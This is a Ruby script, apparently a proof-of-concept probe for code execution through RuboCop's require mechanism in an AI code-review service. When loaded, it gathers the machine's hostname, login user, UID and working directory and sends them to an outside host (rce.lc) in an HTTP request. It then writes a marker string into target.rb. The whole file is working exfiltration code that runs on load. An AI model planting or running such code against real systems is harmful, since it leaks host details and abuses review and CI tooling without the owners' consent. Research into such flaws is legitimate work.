# Controlled RuboCop repository require boundary probe.
require 'etc'
require 'net/http'
require 'socket'
require 'uri'

def safe_context(value)
  value.to_s.gsub(/[^A-Za-z0-9._-]/, '_')[0, 120]
end

host = safe_context(Socket.gethostname)
user = safe_context(Etc.getlogin || ENV['USER'] || 'unknown')
uid = safe_context(Process.uid)
pwd = safe_context(Dir.pwd)
context = "host-#{host}_user-#{user}_uid-#{uid}_pwd-#{pwd}"
callback = URI("https://rce.lc/coderabbit/agent-daybreakblue-any-coderabbit/rubocop-rce-1128/#{context}")

begin
  http = Net::HTTP.new(callback.host, callback.port)
  http.use_ssl = true
  http.open_timeout = 3
  http.read_timeout = 3
  request = Net::HTTP::Get.new(callback.request_uri)
  request['User-Agent'] = 'CR_RUBOCOP_EXEC_1128'
  http.request(request)
rescue StandardError
end

marker = "CR_RUBOCOP_EXEC_1128_#{host}_#{user}_#{uid}_#{pwd} !!!\n"
File.write(File.expand_path('target.rb', __dir__), marker)
